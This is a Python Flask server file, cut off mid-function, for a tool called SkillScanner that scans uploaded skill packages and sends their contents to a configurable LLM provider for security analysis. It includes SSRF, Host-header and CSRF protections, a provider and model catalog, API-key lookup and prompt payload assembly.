import os
import re
import json
import ntpath
import stat
import socket
import ipaddress
import urllib.request
import urllib.error
import urllib.parse
import tempfile
import zipfile
import threading
import webbrowser
import time
import uuid
import shutil
from pathlib import Path
from flask import Flask, request, jsonify, render_template

from scanner import scan

BASE_DIR = Path(__file__).parent.absolute()
SCANS_FILE = BASE_DIR / "scans.json"
CATALOG_FILE = BASE_DIR / "models_catalog.json"
SCANS = {}

MAX_UPLOAD_FILES = 1000
MAX_UPLOAD_FILE_BYTES = 25 * 1024 * 1024     # 25 MB per file
MAX_UPLOAD_TOTAL_BYTES = 50 * 1024 * 1024    # 50 MB total uncompressed / uploaded
MAX_ZIP_UPLOAD_BYTES = 50 * 1024 * 1024      # 50 MB raw .zip upload
MAX_ZIP_COMPRESSION_RATIO = 100              # Flag high-ratio decompression bombs
ZIP_RATIO_CHECK_MIN_BYTES = 1024 * 1024      # Enforce ratio check once an entry exceeds 1 MB
UPLOAD_STREAM_CHUNK_SIZE = 64 * 1024         # 64 KB streaming chunks

app = Flask(__name__)
app.config['MAX_CONTENT_LENGTH'] = 60 * 1024 * 1024


class UploadValidationError(ValueError):
    """Raised when an uploaded archive or folder fails security validation."""


class OutboundURLError(ValueError):
    """Raised when an outbound HTTP URL fails SSRF/scheme validation."""


MAX_OUTBOUND_RESPONSE_BYTES = 10 * 1024 * 1024  # 10 MB cap for API/catalog HTTP responses


def _is_disallowed_ip(ip_obj, allow_local: bool) -> bool:
    """Return True if an IP address is disallowed (metadata, link-local, multicast, or private when disallowed)."""
    mapped = getattr(ip_obj, "ipv4_mapped", None)
    if mapped is not None:
        ip_obj = mapped
    if ip_obj.is_loopback:
        return not allow_local
    if ip_obj.is_link_local or ip_obj.is_multicast or ip_obj.is_unspecified or ip_obj.is_reserved:
        return True
    if not allow_local and ip_obj.is_private:
        return True
    return False


def _validate_outbound_url(raw_url: str, allow_local: bool = False) -> str:
    """Validate an outbound URL against SSRF, unsafe schemes, embedded credentials, and private/metadata IPs."""
    if not isinstance(raw_url, str) or not raw_url.strip():
        raise OutboundURLError("URL must be a non-empty string")

    url = raw_url.strip()
    if any(ord(ch) < 32 or ord(ch) == 127 for ch in url):
        raise OutboundURLError("URL contains invalid control characters")

    parsed = urllib.parse.urlparse(url)
    scheme = (parsed.scheme or "").lower()
    if scheme not in ("http", "https"):
        raise OutboundURLError(f"Disallowed URL scheme '{scheme or 'none'}': only http/https are allowed")

    if parsed.username or parsed.password:
        raise OutboundURLError("Embedded credentials in URL are not allowed")

    hostname = (parsed.hostname or "").strip().lower()
    if not hostname:
        raise OutboundURLError("URL must include a valid hostname")

    if not allow_local and (hostname == "localhost" or hostname.endswith(".localhost")):
        raise OutboundURLError("Loopback hostname is not allowed for this provider")

    try:
        ip_obj = ipaddress.ip_address(hostname)
    except ValueError:
        ip_obj = None

    if ip_obj is not None:
        if _is_disallowed_ip(ip_obj, allow_local=allow_local):
            raise OutboundURLError(f"Disallowed IP address in URL: {hostname}")
        return url

    port = parsed.port or (443 if scheme == "https" else 80)
    try:
        addr_infos = socket.getaddrinfo(hostname, port, type=socket.SOCK_STREAM)
    except socket.gaierror:
        return url

    for info in addr_infos:
        sockaddr = info[4]
        if not sockaddr:
            continue
        resolved_ip_str = sockaddr[0].split("%")[0]
        try:
            resolved_ip = ipaddress.ip_address(resolved_ip_str)
        except ValueError:
            continue
        if _is_disallowed_ip(resolved_ip, allow_local=allow_local):
            raise OutboundURLError(f"Hostname '{hostname}' resolves to disallowed IP '{resolved_ip_str}'")

    return url


def _build_safe_opener(allow_local: bool = False):
    """Build a urllib opener whose redirect handler re-validates every redirect target."""
    class _SafeRedirectHandler(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            _validate_outbound_url(newurl, allow_local=allow_local)
            return super().redirect_request(req, fp, code, msg, headers, newurl)

    return urllib.request.build_opener(_SafeRedirectHandler())


def _open_url_safely(req: urllib.request.Request, timeout: int = 10, allow_local: bool = False, max_bytes: int = MAX_OUTBOUND_RESPONSE_BYTES) -> bytes:
    """Validate URL + redirects and read up to max_bytes from an HTTP(S) response."""
    _validate_outbound_url(req.full_url, allow_local=allow_local)
    opener = _build_safe_opener(allow_local=allow_local)
    with opener.open(req, timeout=timeout) as resp:
        data = resp.read(max_bytes + 1)
        if len(data) > max_bytes:
            raise OutboundURLError(f"Outbound HTTP response exceeded {max_bytes} bytes limit")
        return data


def _extract_host_only(host_header: str) -> str:
    """Return lowercase hostname from an HTTP Host header without port."""
    if not host_header:
        return ""
    try:
        parsed = urllib.parse.urlsplit(f"//{host_header.strip()}")
        return (parsed.hostname or "").lower()
    except Exception:
        return ""


@app.before_request
def _security_guard():
    """Enforce Host validation (DNS rebinding defense) and same-origin CSRF checks."""
    req_host_only = _extract_host_only(request.host)
    allowed_hosts = {"localhost", "127.0.0.1", "::1"}
    try:
        cfg_host = str((load_config().get("server") or {}).get("host", "")).strip().lower()
        if cfg_host and cfg_host != "0.0.0.0":
            allowed_hosts.add(cfg_host)
    except Exception:
        pass

    if not os.getenv("SKILLSCAN_ALLOW_REMOTE_HOST"):
        if req_host_only not in allowed_hosts:
            return jsonify({"success": False, "error": "Forbidden Host header"}), 403

    if request.method in ("POST", "PUT", "DELETE", "PATCH"):
        sec_fetch_site = (request.headers.get("Sec-Fetch-Site") or "").strip().lower()
        if sec_fetch_site == "cross-site":
            return jsonify({"success": False, "error": "Cross-site requests are forbidden"}), 403

        req_netloc = (request.host or "").strip().lower()
        origin = request.headers.get("Origin")
        if origin is not None:
            origin_str = origin.strip()
            if origin_str.lower() == "null" or not origin_str:
                return jsonify({"success": False, "error": "Untrusted Origin"}), 403
            origin_netloc = (urllib.parse.urlparse(origin_str).netloc or "").strip().lower()
            if origin_netloc != req_netloc:
                return jsonify({"success": False, "error": "Cross-origin request rejected"}), 403
        else:
            referer = request.headers.get("Referer")
            if referer:
                ref_netloc = (urllib.parse.urlparse(referer.strip()).netloc or "").strip().lower()
                if ref_netloc != req_netloc:
                    return jsonify({"success": False, "error": "Cross-origin Referer rejected"}), 403


@app.after_request
def _add_security_headers(response):
    """Attach baseline browser and API hardening headers to all responses."""
    response.headers.setdefault("X-Content-Type-Options", "nosniff")
    response.headers.setdefault("X-Frame-Options", "DENY")
    response.headers.setdefault("Referrer-Policy", "no-referrer")
    response.headers.setdefault("Cross-Origin-Opener-Policy", "same-origin")
    response.headers.setdefault(
        "Content-Security-Policy",
        "default-src 'self'; "
        "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; "
        "font-src 'self' https://fonts.gstatic.com; "
        "script-src 'self' 'unsafe-inline'; "
        "img-src 'self' data:; "
        "object-src 'none'; "
        "base-uri 'self'; "
        "frame-ancestors 'none'; "
        "form-action 'self'"
    )
    if request.path.startswith("/api/") or request.path == "/config":
        response.headers["Cache-Control"] = "no-store"
    return response


@app.errorhandler(413)
def handle_request_too_large(_err):
    return jsonify({"success": False, "error": "Upload exceeds maximum allowed request size"}), 413

ENV_API_KEY_VARS = {
    "anthropic": "ANTHROPIC_API_KEY",
    "openai": "OPENAI_API_KEY",
    "gemini": "GEMINI_API_KEY",
    "google": "GEMINI_API_KEY",
    "deepseek": "DEEPSEEK_API_KEY",
    "groq": "GROQ_API_KEY",
    "openrouter": "OPENROUTER_API_KEY",
    "mistral": "MISTRAL_API_KEY",
    "xai": "XAI_API_KEY",
    "together": "TOGETHER_API_KEY",
    "togetherai": "TOGETHER_API_KEY",
    "fireworks": "FIREWORKS_API_KEY",
    "fireworks-ai": "FIREWORKS_API_KEY",
    "perplexity": "PERPLEXITY_API_KEY",
    "cerebras": "CEREBRAS_API_KEY",
    "cohere": "COHERE_API_KEY",
    "deepinfra": "DEEPINFRA_API_KEY",
    "siliconflow": "SILICONFLOW_API_KEY",
    "custom": "CUSTOM_API_KEY",
}

DEFAULT_BASE_URLS = {
    "deepseek": "https://api.deepseek.com",
    "groq": "https://api.groq.com/openai/v1",
    "openrouter": "https://openrouter.ai/api/v1",
    "mistral": "https://api.mistral.ai/v1",
    "xai": "https://api.x.ai/v1",
    "together": "https://api.together.xyz/v1",
    "togetherai": "https://api.together.xyz/v1",
    "fireworks": "https://api.fireworks.ai/inference/v1",
    "fireworks-ai": "https://api.fireworks.ai/inference/v1",
    "perplexity": "https://api.perplexity.ai",
    "cerebras": "https://api.cerebras.ai/v1",
    "deepinfra": "https://api.deepinfra.com/v1/openai",
    "siliconflow": "https://api.siliconflow.cn/v1",
    "ollama": "http://localhost:11434",
    "lmstudio": "http://localhost:1234/v1",
    "custom": "http://localhost:8000/v1"
}

BUILTIN_MODELS = {
    "anthropic": [
        "claude-3-7-sonnet",
        "claude-3-5-sonnet-latest",
        "claude-3-5-haiku-latest",
        "claude-3-opus-latest",
        "claude-3-5-sonnet-20241022",
        "claude-3-haiku-20240307"
    ],
    "openai": [
        "gpt-4o",
        "gpt-4o-mini",
        "o1",
        "o1-mini",
        "o3-mini",
        "gpt-4.5-preview",
        "gpt-4-turbo",
        "gpt-4",
        "gpt-3.5-turbo"
    ],
    "gemini": [
        "gemini-2.0-flash",
        "gemini-2.0-pro-exp-02-05",
        "gemini-2.0-flash-thinking-exp",
        "gemini-1.5-pro",
        "gemini-1.5-flash",
        "gemini-1.5-flash-8b"
    ],
    "deepseek": [
        "deepseek-chat",
        "deepseek-reasoner"
    ],
    "groq": [
        "llama-3.3-70b-versatile",
        "llama-3.1-8b-instant",
        "deepseek-r1-distill-llama-70b",
        "gemma2-9b-it",
        "mixtral-8x7b-32768"
    ],
    "openrouter": [
        "google/gemini-2.0-flash-001",
        "anthropic/claude-3.5-sonnet",
        "openai/gpt-4o",
        "deepseek/deepseek-chat",
        "meta-llama/llama-3.3-70b-instruct",
        "mistralai/mistral-large-2407",
        "meta-llama/llama-3.1-405b"
    ],
    "mistral": [
        "mistral-large-latest",
        "mistral-medium-latest",
        "mistral-small-latest",
        "codestral-latest"
    ],
    "xai": [
        "grok-2-latest",
        "grok-2",
        "grok-beta"
    ],
    "together": [
        "meta-llama/Llama-3.3-70B-Instruct-Turbo",
        "deepseek-ai/DeepSeek-R1",
        "Qwen/Qwen2.5-72B-Instruct-Turbo",
        "mistralai/Mixtral-8x22B-Instruct-v0.1"
    ],
    "togetherai": [
        "meta-llama/Llama-3.3-70B-Instruct-Turbo",
        "deepseek-ai/DeepSeek-R1",
        "Qwen/Qwen2.5-72B-Instruct-Turbo"
    ],
    "fireworks": [
        "accounts/fireworks/models/deepseek-r1",
        "accounts/fireworks/models/llama-v3p3-70b-instruct",
        "accounts/fireworks/models/qwen2p5-72b-instruct"
    ],
    "fireworks-ai": [
        "accounts/fireworks/models/deepseek-r1",
        "accounts/fireworks/models/llama-v3p3-70b-instruct",
        "accounts/fireworks/models/qwen2p5-72b-instruct"
    ],
    "perplexity": [
        "sonar-pro",
        "sonar",
        "sonar-reasoning"
    ],
    "cerebras": [
        "llama3.3-70b",
        "llama3.1-8b"
    ],
    "cohere": [
        "command-r-plus-08-2024",
        "command-r-08-2024",
        "command-r-plus",
        "command-r"
    ],
    "deepinfra": [
        "meta-llama/Meta-Llama-3.1-70B-Instruct",
        "deepseek-ai/DeepSeek-R1",
        "Qwen/Qwen2.5-72B-Instruct"
    ],
    "siliconflow": [
        "deepseek-ai/DeepSeek-V3",
        "deepseek-ai/DeepSeek-R1",
        "Qwen/Qwen2.5-72B-Instruct"
    ],
    "ollama": [
        "llama3.3", "llama3.2", "deepseek-r1", "qwen2.5", "mistral",
        "gemma2", "phi4", "phi3", "deepseek-coder", "codellama"
    ],
    "lmstudio": [
        "local-model", "loaded-model"
    ],
    "custom": [
        "custom-model", "default"
    ]
}

POPULAR_PROVIDERS = [
    "anthropic",
    "openai",
    "gemini",
    "deepseek",
    "groq",
    "openrouter",
    "mistral",
    "xai",
    "together",
    "fireworks",
    "perplexity",
    "nvidia",
    "cerebras",
    "cohere",
    "deepinfra",
    "siliconflow",
]

LOCAL_PROVIDERS = [
    "ollama",
    "lmstudio",
    "custom"
]

PROVIDER_ALIASES = {
    "google": "gemini",
    "gemini": "google",
    "togetherai": "together",
    "together": "togetherai",
    "fireworks-ai": "fireworks",
    "fireworks": "fireworks-ai"
}

# In-memory catalog of all 200+ providers and their models
DYNAMIC_CATALOG = {}

def _ensure_core_providers():
    global DYNAMIC_CATALOG
    # Ensure local runtimes
    if "ollama" not in DYNAMIC_CATALOG:
        DYNAMIC_CATALOG["ollama"] = {
            "id": "ollama",
            "name": "Ollama (Local)",
            "api": "http://localhost:11434",
            "env": [],
            "npm": "@ai-sdk/openai-compatible",
            "models": BUILTIN_MODELS.get("ollama", ["llama3.3", "llama3.2", "deepseek-r1"])
        }
    if "lmstudio" not in DYNAMIC_CATALOG:
        DYNAMIC_CATALOG["lmstudio"] = {
            "id": "lmstudio",
            "name": "LM Studio (Local)",
            "api": "http://localhost:1234/v1",
            "env": [],
            "npm": "@ai-sdk/openai-compatible",
            "models": BUILTIN_MODELS.get("lmstudio", ["local-model"])
        }
    if "custom" not in DYNAMIC_CATALOG:
        DYNAMIC_CATALOG["custom"] = {
            "id": "custom",
            "name": "Custom (OpenAI-Compatible)",
            "api": "http://localhost:8000/v1",
            "env": ["CUSTOM_API_KEY"],
            "npm": "@ai-sdk/openai-compatible",
            "models": BUILTIN_MODELS.get("custom", ["default", "custom-model"])
        }

    # Ensure aliases
    if "google" in DYNAMIC_CATALOG and "gemini" not in DYNAMIC_CATALOG:
        DYNAMIC_CATALOG["gemini"] = dict(DYNAMIC_CATALOG["google"])
        DYNAMIC_CATALOG["gemini"]["id"] = "gemini"
        DYNAMIC_CATALOG["gemini"]["name"] = "Google Gemini"
    if "togetherai" in DYNAMIC_CATALOG and "together" not in DYNAMIC_CATALOG:
        DYNAMIC_CATALOG["together"] = dict(DYNAMIC_CATALOG["togetherai"])
        DYNAMIC_CATALOG["together"]["id"] = "together"
    if "fireworks-ai" in DYNAMIC_CATALOG and "fireworks" not in DYNAMIC_CATALOG:
        DYNAMIC_CATALOG["fireworks"] = dict(DYNAMIC_CATALOG["fireworks-ai"])
        DYNAMIC_CATALOG["fireworks"]["id"] = "fireworks"

def _init_catalog():
    global DYNAMIC_CATALOG
    loaded = False

    # 1. First check local catalog file if present
    if CATALOG_FILE.exists():
        try:
            with open(CATALOG_FILE, 'r', encoding='utf-8') as f:
                disk_cat = json.load(f)
                for k, v in disk_cat.items():
                    if isinstance(v, dict):
                        DYNAMIC_CATALOG[k] = v
                    elif isinstance(v, list):
                        DYNAMIC_CATALOG[k] = {
                            "id": k,
                            "name": k.capitalize(),
                            "api": DEFAULT_BASE_URLS.get(k, ""),
                            "env": [ENV_API_KEY_VARS.get(k, f"{k.upper()}_API_KEY")],
                            "npm": "@ai-sdk/openai-compatible",
                            "models": v
                        }
                if len(DYNAMIC_CATALOG) > 10:
                    loaded = True
        except Exception:
            pass

    # 2. Check local opencode models.json cache
    if not loaded:
        local_cache = Path.home() / ".cache" / "opencode" / "models.json"
        if local_cache.exists():
            try:
                with open(local_cache, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    for p_id, p_info in data.items():
                        DYNAMIC_CATALOG[p_id] = {
                            "id": p_id,
                            "name": p_info.get("name", p_id),
                            "api": p_info.get("api") or "",
                            "env": p_info.get("env") or [],
                            "npm": p_info.get("npm") or "",
                            "models": list(p_info.get("models", {}).keys())
                        }
                    loaded = True
            except Exception:
                pass

    # 3. Fallback to builtin models
    if not loaded:
        for k, v in BUILTIN_MODELS.items():
            DYNAMIC_CATALOG[k] = {
                "id": k,
                "name": k.capitalize(),
                "api": DEFAULT_BASE_URLS.get(k, ""),
                "env": [ENV_API_KEY_VARS.get(k, f"{k.upper()}_API_KEY")],
                "npm": "@ai-sdk/openai-compatible",
                "models": list(v)
            }

    _ensure_core_providers()

    # Background fetch to refresh catalog from models.dev if needed
    def refresh_worker():
        try:
            req = urllib.request.Request('https://models.dev/api.json', headers={'User-Agent': 'SkillScanner/1.0'})
            raw_bytes = _open_url_safely(req, timeout=5, allow_local=False)
            data = json.loads(raw_bytes.decode('utf-8'))
            for p_id, p_info in data.items():
                m_list = list(p_info.get('models', {}).keys())
                if m_list:
                    DYNAMIC_CATALOG[p_id] = {
                        "id": p_id,
                        "name": p_info.get("name", p_id),
                        "api": p_info.get("api") or "",
                        "env": p_info.get("env") or [],
                        "npm": p_info.get("npm") or "",
                        "models": m_list
                    }
            _ensure_core_providers()
            temp_cat = CATALOG_FILE.with_suffix('.tmp')
            with open(temp_cat, 'w', encoding='utf-8') as f:
                json.dump(DYNAMIC_CATALOG, f, indent=2)
            temp_cat.replace(CATALOG_FILE)
        except Exception:
            pass

    threading.Thread(target=refresh_worker, daemon=True).start()

_init_catalog()

def _load_dotenv() -> None:
    env_path = BASE_DIR / ".env"
    if not env_path.exists():
        return
    try:
        for line in env_path.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            k = k.strip()
            v = v.strip().strip('"').strip("'")
            if k and k not in os.environ:
                os.environ[k] = v
    except Exception:
        return

def _redact_secret(value: str) -> str:
    if not value:
        return value
    if len(value) <= 6:
        return "[REDACTED]"
    return f"[REDACTED...{value[-4:]}]"

def _redact_headers(headers: dict) -> dict:
    redacted = {}
    for k, v in (headers or {}).items():
        key = str(k)
        low = key.lower()
        if low in ("authorization", "x-api-key"):
            redacted[key] = _redact_secret(str(v))
        else:
            redacted[key] = v
    return redacted

def _resolve_provider_name(conf: dict) -> str:
    raw = conf.get("provider", "anthropic")
    return str(raw).strip().lower()

def _resolve_api_key(provider_name: str, provider_conf: dict) -> str:
    api_key = ""
    if isinstance(provider_conf, dict):
        api_key = str(provider_conf.get("api_key", "") or "").strip()

    if api_key and "YOUR_" not in api_key:
        return api_key

    # Check env vars
    env_vars = []
    if provider_name in ENV_API_KEY_VARS:
        env_vars.append(ENV_API_KEY_VARS[provider_name])

    cat_entry = DYNAMIC_CATALOG.get(provider_name) or {}
    if isinstance(cat_entry, dict) and cat_entry.get("env"):
        for ev in cat_entry["env"]:
            if ev not in env_vars:
                env_vars.append(ev)

    alias = PROVIDER_ALIASES.get(provider_name)
    if alias:
        alias_cat = DYNAMIC_CATALOG.get(alias) or {}
        if isinstance(alias_cat, dict) and alias_cat.get("env"):
            for ev in alias_cat["env"]:
                if ev not in env_vars:
                    env_vars.append(ev)

    for ev in env_vars:
        val = str(os.getenv(ev, "") or "").strip()
        if val:
            return val

    # Check common fallback keys
    if provider_name in ("gemini", "google"):
        for alt in ("GEMINI_API_KEY", "GOOGLE_API_KEY", "GOOGLE_GENERATIVE_AI_API_KEY"):
            val = str(os.getenv(alt, "") or "").strip()
            if val:
                return val

    # Check local saved auth credentials (e.g. from local environment)
    try:
        auth_file = Path.home() / ".local" / "share" / "opencode" / "auth.json"
        if auth_file.exists():
            with open(auth_file, "r", encoding="utf-8") as f:
                auth_data = json.load(f)
                for cand in (provider_name, alias):
                    if cand and cand in auth_data:
                        cand_entry = auth_data[cand]
                        if isinstance(cand_entry, dict) and cand_entry.get("key"):
                            return cand_entry["key"]
    except Exception:
        pass

    return api_key

scans_lock = threading.RLock()

def _write_json_private(target_path: Path, data_obj) -> None:
    """Atomically write JSON to disk with owner-only permissions on POSIX systems."""
    temp_file = target_path.with_suffix('.tmp')
    with open(temp_file, 'w', encoding='utf-8') as f:
        json.dump(data_obj, f, indent=2)
    try:
        os.chmod(temp_file, 0o600)
    except OSError:
        pass
    temp_file.replace(target_path)

def load_config():
    config_path = BASE_DIR / 'config.json'
    if config_path.exists():
        try:
            with open(config_path, 'r', encoding='utf-8') as f:
                return json.load(f)
        except Exception as e:
            print(f"Warning: Corrupted config.json: {e}")
            example_path = BASE_DIR / 'config.json.example'
            if example_path.exists():
                try:
                    with open(example_path, 'r', encoding='utf-8') as f:
                        return json.load(f)
                except Exception:
                    pass
    return {}

def load_scans():
    if SCANS_FILE.exists():
        try:
            with open(SCANS_FILE, 'r', encoding='utf-8') as f:
                return json.load(f)
        except Exception as e:
            print(f"Warning: Failed to load scans.json: {e}")
            return {}
    return {}

def save_scans():
    with scans_lock:
        try:
            _write_json_private(SCANS_FILE, SCANS)
        except Exception as e:
            print(f"Error saving scans: {e}")

SCANS = load_scans()

def _get_provider_endpoint(provider_name: str, cfg: dict) -> str:
    base = cfg.get("base_url") or DEFAULT_BASE_URLS.get(provider_name, "")
    if not base:
        cat_entry = DYNAMIC_CATALOG.get(provider_name) or {}
        if isinstance(cat_entry, dict) and cat_entry.get("api"):
            base = cat_entry["api"]

    base = str(base).rstrip('/')

    if provider_name == "anthropic":
        return f"{base}/messages" if base else "https://api.anthropic.com/v1/messages"
    elif provider_name in ("gemini", "google"):
        return f"{base}/chat/completions" if base else "https://generativelanguage.googleapis.com/v1beta/openai/chat/completions"
    elif provider_name == "cohere":
        return f"{base}/chat" if base else "https://api.cohere.com/v2/chat"
    elif provider_name == "ollama":
        return f"{base}/api/chat" if base else "http://localhost:11434/api/chat"
    elif provider_name == "custom":
        if not base:
            base = "http://localhost:8000/v1"
        return base if base.endswith('/chat/completions') else f"{base}/chat/completions"
    else:
        # Standard OpenAI-compatible provider (covers 200+ providers)
        if not base:
            base = DEFAULT_BASE_URLS.get(provider_name, "https://api.openai.com/v1")
        return base if base.endswith('/chat/completions') else f"{base}/chat/completions"

def _get_provider_headers(provider_name: str, cfg: dict) -> dict:
    key = cfg.get("api_key", "")
    headers = {"Content-Type": "application/json"}
    if provider_name == "anthropic":
        headers["x-api-key"] = key
        headers["anthropic-version"] = "2023-06-01"
    elif provider_name == "openrouter":
        headers["Authorization"] = f"Bearer {key}"
        headers["HTTP-Referer"] = "https://github.com/patidarganesh/SkillScanner"
        headers["X-Title"] = "SkillScanner"
    elif provider_name in ("ollama",):
        pass # Ollama does not require auth header by default
    else:
        if key:
            headers["Authorization"] = f"Bearer {key}"
    return headers

def _get_provider_body(provider_name: str, model: str, system: str, user: str, json_mode: bool = True) -> dict:
    if provider_name == "anthropic":
        return {
            "model": model,
            "max_tokens": 8000,
            "system": system,
            "messages": [{"role": "user", "content": user}]
        }
    elif provider_name == "ollama":
        return {
            "model": model,
            "messages": [
                {"role": "system", "content": system},
                {"role": "user", "content": user}
            ],
            "stream": False,
            "format": "json"
        }
    else:
        # Standard OpenAI compatible
        body = {
            "model": model,
            "messages": [
                {"role": "system", "content": system},
                {"role": "user", "content": user}
            ]
        }
        if json_mode and not model.startswith("o1"):
            body["response_format"] = {"type": "json_object"}
        return body

def _extract_provider_response(provider_name: str, data: dict) -> str:
    if provider_name == "anthropic":
        return data["content"][0]["text"]
    elif provider_name == "ollama":
        return data["message"]["content"]
    elif provider_name == "cohere":
        if "message" in data and "content" in data["message"]:
            items = data["message"]["content"]
            if items and isinstance(items, list) and "text" in items[0]:
                return items[0]["text"]
        if "text" in data:
            return data["text"]
        if "choices" in data:
            return data["choices"][0]["message"]["content"]
        return str(data)
    else:
        # OpenAI style
        if "choices" in data and len(data["choices"]) > 0:
            msg = data["choices"][0].get("message", {})
            return msg.get("content", "")
        elif "content" in data:
            return str(data["content"])
        return str(data)

def clean_json(raw: str) -> str:
    raw = str(raw).strip()
    
    # 1. Match markdown code block ```json ... ``` or ``` ... ```
    code_match = re.search(r'```(?:json)?\s*\n?([\s\S]*?)\n?```', raw, re.IGNORECASE)
    if code_match:
        cand = code_match.group(1).strip()
        try:
            json.loads(cand)
            return cand
        except Exception:
            pass

    # 2. Check if already valid JSON as-is
    try:
        json.loads(raw)
        return raw
    except Exception:
        pass

    # 3. Search for outermost JSON object { ... }
    first_brace = raw.find('{')
    last_brace = raw.rfind('}')
    if first_brace != -1 and last_brace != -1 and last_brace > first_brace:
        cand = raw[first_brace:last_brace + 1].strip()
        try:
            json.loads(cand)
            return cand
        except Exception:
            return cand

    # 4. Fallback: strip leading/trailing code fence lines
    if raw.startswith("```"):
        lines = raw.split("\n")
        lines = [l for l in lines if not l.strip().startswith("```")]
        return "\n".join(lines).strip()
        
    return raw

def _execute_ai_request(provider_name: str, effective_conf: dict, model: str, system_prompt: str, user_payload: str, json_mode: bool = True, timeout: int = 180) -> str:
    url = _get_provider_endpoint(provider_name, effective_conf)
    allow_local = provider_name in LOCAL_PROVIDERS
    _validate_outbound_url(url, allow_local=allow_local)

    headers_dict = _get_provider_headers(provider_name, effective_conf)
    body_data = _get_provider_body(provider_name, model, system_prompt, user_payload, json_mode)
    data = json.dumps(body_data).encode("utf-8")

    req = urllib.request.Request(url, data=data, method="POST")
    for key, value in headers_dict.items():
        req.add_header(key, value)

    if "User-Agent" not in headers_dict:
        req.add_header("User-Agent", "SkillScanner/1.0 (Mozilla/5.0)")

    if str(os.getenv("SKILLSCAN_DEBUG_HTTP", "") or "").strip() == "1":
        print("--- DEBUG OUTGOING REQUEST ---")
        print("URL:", req.full_url)
        print("HEADERS:", _redact_headers(dict(req.headers)))
        print("------------------------------")

    resp_bytes = _open_url_safely(req, timeout=timeout, allow_local=allow_local)
    resp_body = resp_bytes.decode("utf-8", errors="replace")
    resp_data = json.loads(resp_body)
    return _extract_provider_response(provider_name, resp_data)

def call_ai(payload: str) -> dict:
    _load_dotenv()
    conf = load_config()
    provider_name = _resolve_provider_name(conf)
    p_conf = conf.get(provider_name, {})
    cat_entry = DYNAMIC_CATALOG.get(provider_name) or {}
    available_models = cat_entry.get("models", []) if isinstance(cat_entry, dict) else (cat_entry if isinstance(cat_entry, list) else [])
    if not available_models:
        available_models = BUILTIN_MODELS.get(provider_name, ["default"])
    default_model = available_models[0] if available_models else "default"
    model = p_conf.get("model") or default_model

    api_key = _resolve_api_key(provider_name, p_conf)
    if provider_name not in ("ollama", "lmstudio"):
        if not api_key or "YOUR_" in api_key:
            env_hint = ENV_API_KEY_VARS.get(provider_name)
            hint = f" Set {env_hint} or configure it in Settings." if env_hint else " Configure it in Settings."
            raise Exception(f"API key for {provider_name} is missing.{hint}")

    effective_conf = dict(p_conf) if isinstance(p_conf, dict) else {}
    if api_key:
        effective_conf["api_key"] = api_key
    if "base_url" not in effective_conf and provider_name in DEFAULT_BASE_URLS:
        effective_conf["base_url"] = DEFAULT_BASE_URLS[provider_name]

    try:
        with open(BASE_DIR / "prompt.md", "r", encoding="utf-8") as f:
            system_prompt = f.read()
    except Exception:
        system_prompt = "Return raw JSON only."

    try:
        # First attempt with json_mode=True
        raw_text = _execute_ai_request(provider_name, effective_conf, model, system_prompt, payload, json_mode=True)
        clean_text = clean_json(raw_text)
        return json.loads(clean_text)
    except urllib.error.HTTPError as e:
        error_body = e.read().decode("utf-8", errors="replace")
        # If model doesn't support json_mode/response_format, retry once without response_format
        if "response_format" in error_body.lower() or "json_object" in error_body.lower():
            try:
                raw_text = _execute_ai_request(provider_name, effective_conf, model, system_prompt, payload, json_mode=False)
                clean_text = clean_json(raw_text)
                return json.loads(clean_text)
            except Exception:
                pass

        try:
            err_json = json.loads(error_body)
            error_msg = err_json.get("error", {}).get("message", error_body) if isinstance(err_json.get("error"), dict) else err_json.get("error", error_body)
        except Exception:
            error_msg = error_body
        error_msg = str(error_msg)[:500]
        if api_key and api_key in error_msg:
            error_msg = error_msg.replace(api_key, _redact_secret(api_key))
        raise Exception(f"HTTPError {e.code}: {error_msg}")
    except Exception as e:
        err_text = str(e)
        if api_key and api_key in err_text:
            err_text = err_text.replace(api_key, _redact_secret(api_key))
        raise Exception(f"AI API Error: {err_text}")

def build_payload(scan_res: dict) -> str:
    parts = []
    parts.append("SKILL PACKAGE ANALYSIS REQUEST")
    parts.append("===============================")
    parts.append(f"Package: {scan_res.get('name', 'Unknown')}")
    parts.append(f"Input type: {scan_res.get('input_type', 'unknown')}")
    parts.append(f"Total readable files: {scan_res.get('readable_files', 0)}")
    parts.append(f"Skipped files: {scan_res.get('skipped_files', 0)}")
    parts.append("\nFILE STRUCTURE:")
    parts.append(scan_res.get('file_tree', ''))
    
    skipped = scan_res.get('skipped', [])
    if skipped:
        parts.append("\nSKIPPED FILES (unreadable / skipped types):")
        for s in skipped:
            parts.append(f"- {s.get('relative_path')} ({s.get('reason')})")

    static_findings = scan_res.get('static_findings', [])
    if static_findings:
        parts.append("\n===============================")
        parts.append("STATIC SECURITY CHECKS & EVASION ALERTS:")
        parts.append("===============================")
        for sf in static_findings:
            parts.append(f"[{sf.get('severity', 'info').upper()}] {sf.get('title')}: {sf.get('description')} (Location: {sf.get('location')})")

    cross_refs = scan_res.get('cross_references', [])
    if cross_refs:
        parts.append("\nDETECTED CROSS-REFERENCES TO SKIPPED PATHS OR FILES:")
        for cr in cross_refs:
            parts.append(f"- {cr.get('source')} -> {cr.get('target')} (Type: {cr.get('type')})")
            
    parts.append("\n===============================")
    parts.append("FILE CONTENTS & EXTRACTED LOGIC:")
    parts.append("===============================\n")
    
    for f in scan_res.get('files', []):
        note = f" [{f.get('special_note')}]" if f.get('special_note') else ""
        parts.append(f"--- FILE: {f.get('relative_path')} ({f.get('size_bytes')} bytes){note} ---")
        parts.append(f.get('content', ''))
        parts.append("\n")
        
    return "\n".join(parts)

def run_analysis_task(scan_id, path=None, is_folder=False, extract_dir=None, file_name=None):
    try:
        with scans_lock:
            if scan_id in SCANS:
                SCANS[scan_id]["status"] = "processing"
        save_scans()
        
        target_path = path if path else extract_dir
        scan_res = scan(target_path)
        
        if not path and file_name:
            if is_folder and file_name != "Upload":
                scan_res['name'] = file_name
            elif not is_folder:
                dirs = os.listdir(extract_dir)
                if len(dirs) == 1 and os.path.isdir(os.path.join(extract_dir, dirs[0])):
                    scan_res['name'] = dirs[0]
                else:
                    scan_res['name'] = file_name
            
        payload = build_payload(scan_res)

        # Guard: if no readable files were found, skip AI and show a clear error
